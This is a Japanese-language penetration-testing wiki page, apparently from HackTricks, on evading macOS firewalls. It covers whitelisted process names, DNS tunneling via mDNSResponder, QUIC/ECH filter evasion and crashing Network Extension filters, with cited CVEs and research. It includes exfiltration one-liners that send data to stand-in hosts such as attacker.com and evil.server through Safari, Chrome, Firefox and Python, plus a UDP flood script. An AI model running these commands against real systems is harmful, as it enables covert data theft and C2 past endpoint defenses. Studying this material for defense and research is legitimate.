# <span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>macOSファイアウォールの回避

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>確認された手法

以下の手法は、一部のmacOSファイアウォールアプリで有効であることが確認されています。

### <span class="translation-source-anchor" id="abusing-whitelist-names"></span>ホワイトリストに登録された名前の悪用

- たとえば、マルウェアに **`launchd`** のような、よく知られたmacOSプロセスの名前を付ける

### <span class="translation-source-anchor" id="synthetic-click"></span>合成クリック

- ファイアウォールがユーザーに許可を求めたら、マルウェアに**許可をクリック**させる

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Apple署名付きバイナリを使う**

- **`curl`** のほか、**`whois`** なども使う

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>よく知られたAppleのドメイン

ファイアウォールが **`apple.com`** や **`icloud.com`** など、よく知られたAppleのドメインへの接続を許可している可能性があります。また、iCloudをC2として利用できる場合もあります。

### <span class="translation-source-anchor" id="generic-bypass"></span>一般的な回避方法

ファイアウォールの回避を試みるためのアイデア

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>許可されているトラフィックを確認する

許可されているトラフィックを把握すると、ホワイトリストに登録されている可能性のあるドメインや、それらへのアクセスを許可されているアプリケーションを特定するのに役立ちます

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>DNSの悪用

macOSでは、プロセスがDNSサーバーと**直接**通信することはありません。名前解決は**XPC**経由で、Apple署名付きのシステムデーモンである **`mDNSResponder`**（`/usr/sbin/mDNSResponder`）が仲介します。そのため、マシン上のすべての名前解決は、要求元のプロセスではなく **`mDNSResponder`から**のトラフィックとしてホストを離れます。そのため、ファイアウォールはこのデーモンを無条件に信頼する傾向があります。デーモンを拒否すると、システム全体の名前解決が機能しなくなるためです。<sup>[[1]](#references)</sup>

その結果、ファイアウォールがマルウェア自身のソケットをブロックしていても、DNSは利用可能な通信経路として残ります。<sup>[[1]](#references)</sup>

1. マルウェアが`evil.com`への接続を試みます。ファイアウォールはマルウェア**自身**の外向き接続を検査し、**ブロック**します。
2. その代わりにマルウェアは、XPC経由で`mDNSResponder`に`evil.com`の**名前解決**を要求します。
3. ファイアウォールはその結果生じたクエリを検査し、信頼されたApple署名付きのリゾルバーが送信元であることを確認して、**許可します**。
4. クエリはDNSサーバーに到達します。そして攻撃者が`evil.com`の権威DNSサーバーを運用していれば、通信の両端を掌握できます。

攻撃者はそのゾーンを所有しているため、「接続」は一切必要ありません。データは**問い合わせラベル**（例：`<encoded-chunk>.evil.com`）に紛れ込ませて外部に送信され、コマンドは**応答レコード**（TXT、A、CNAME…）に含めて返されます。これは、完全に許可リストに登録されたプロセスを利用する、典型的なDNSトンネリングです。

権限のないプロセスであればどれでもデーモンを直接操作できるため、経路が開いていることを簡単に確認できます。

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-browser-apps"></span>ブラウザーアプリ経由

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-processes-injections"></span>プロセスへのインジェクション経由

任意のサーバーへの接続が許可されているプロセスに**コードをインジェクション**できれば、ファイアウォールの保護を回避できます。


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>macOSの最近のファイアウォール回避の脆弱性（2023～2025年）

### <span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>Webコンテンツフィルタ（スクリーンタイム）の回避 – **CVE-2024-44206**
2024年7月、AppleはSafari/WebKitの重大なバグを修正しました。このバグにより、スクリーンタイムの保護者向けコントロールで使われる、システム全体の「Webコンテンツフィルタ」が破られていました。
特別に細工されたURI（たとえば、「://」を二重にURLエンコードしたもの）はスクリーンタイムのACLでは認識されない一方、WebKitでは受け入れられるため、リクエストはフィルタリングされずに送信されます。そのため、URLを開けるプロセス（サンドボックス化されたコードや署名のないコードも含む）であれば、ユーザーまたはMDMプロファイルによって明示的にブロックされたドメインにもアクセスできます。<sup>[[2]](#references)</sup>

実地テスト（未修正のシステム）：

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>macOS 14「Sonoma」初期版におけるPacket Filter（PF）のルール順序バグ
macOS 14のベータ期間中、Appleは **`pfctl`** を囲むユーザー空間ラッパーにリグレッションを導入しました。
（多くのVPNキルスイッチで使われる）`quick`キーワードを付けて追加されたルールが黙って無視され、VPN／ファイアウォールのGUIに*ブロック済み*と表示されていても、通信が漏えいしました。このバグは複数のVPNベンダーによって確認され、RC 2（ビルド23A344）で修正されました。<sup>[[6]](#references)</sup>

簡易リークチェック：

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Apple署名済みヘルパーサービスの悪用（レガシー版 – macOS 11.2より前）
macOS 11.2より前は、**`ContentFilterExclusionList`** に約50個のApple製バイナリ（**`nsurlsessiond`** やApp Storeなど）が登録されており、Network Extensionフレームワークを使って実装されたソケットフィルタ型ファイアウォール（LuLu、Little Snitchなど）をすべて回避できました。
マルウェアは、除外対象のプロセスを起動するか、そこにコードをインジェクションするだけで、すでに許可されているソケットを使って自身の通信をトンネリングできました。AppleはmacOS 11.2で除外リストを完全に削除しましたが、アップグレードできないシステムでは、この手法は今も関係があります。<sup>[[3]](#references)</sup>

概念実証の例（11.2より前）：

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>QUIC/ECHによるネットワーク拡張ドメインフィルターの回避（macOS 12以降）
NEFilter Packet/Data Providerは、TLS ClientHelloのSNI/ALPNを基準に判定します。**QUIC上のHTTP/3（UDP/443）** と**暗号化されたClient Hello（ECH）** を使うと、SNIは暗号化されたままとなり、NetExtは通信フローを解析できず、ホスト名ルールがフェイルオープンすることが多いため、DNSに触れることなくマルウェアがブロック対象ドメインに到達できてしまいます。<sup>[[5]](#references)</sup>

最小限のPoC：

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

QUIC/ECHが有効なままなら、ホスト名フィルターを簡単に回避できます。

### <span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>macOS 15「Sequoia」のネットワーク拡張の不安定さ（2024～2025年）
15.0/15.1の初期ビルドでは、サードパーティ製の**ネットワーク拡張**フィルター（LuLu、Little Snitch、Defender、SentinelOneなど）がクラッシュします。フィルターが再起動するとmacOSは通信フロールールを破棄し、多くの製品はフェイルオープンします。フィルターに数千の短時間UDPフローを送りつける（またはQUIC/ECHを強制する）と、クラッシュを繰り返し誘発でき、GUI上ではファイアウォールが稼働中と表示されたまま、C2通信やデータ流出の隙が生まれます。<sup>[[4]](#references)</sup>

簡単な再現手順（安全なラボ環境）：

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>最新macOS向けのツール活用のヒント

1. GUIファイアウォールが生成する現在のPFルールを確認する：
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. すでに*outgoing-network*エンタイトルメントを持つバイナリを列挙する（便乗に便利）：
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. Objective-C/Swiftで独自のNetwork Extensionコンテンツフィルターをプログラムから登録します。  
   ローカルソケットにパケットを転送する、ルートレスの最小限のPoCは、Patrick Wardleの**LuLu**ソースコードで公開されています。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [DEF CON 26 - Patrick Wardle - ファイア＆アイス：macOSファイアウォールの構築と突破](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [AppleのWebコンテンツフィルターのバイパスによりブロック済みコンテンツへの無制限アクセスが可能に（CVE-2024-44206）- Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple、アプリによるファイアウォールセキュリティ回避を可能にしていたmacOSの機能を削除 - The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [macOS Sequoiaアップデート後にサイバーセキュリティ製品が動作不良に - SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [ネットワーク保護を利用してmacOSから悪意のあるサイトへの接続を防ぐ - Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [macOS 14 Sonomaのファイアウォールのバグを修正! - Mullvad VPN Blog](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
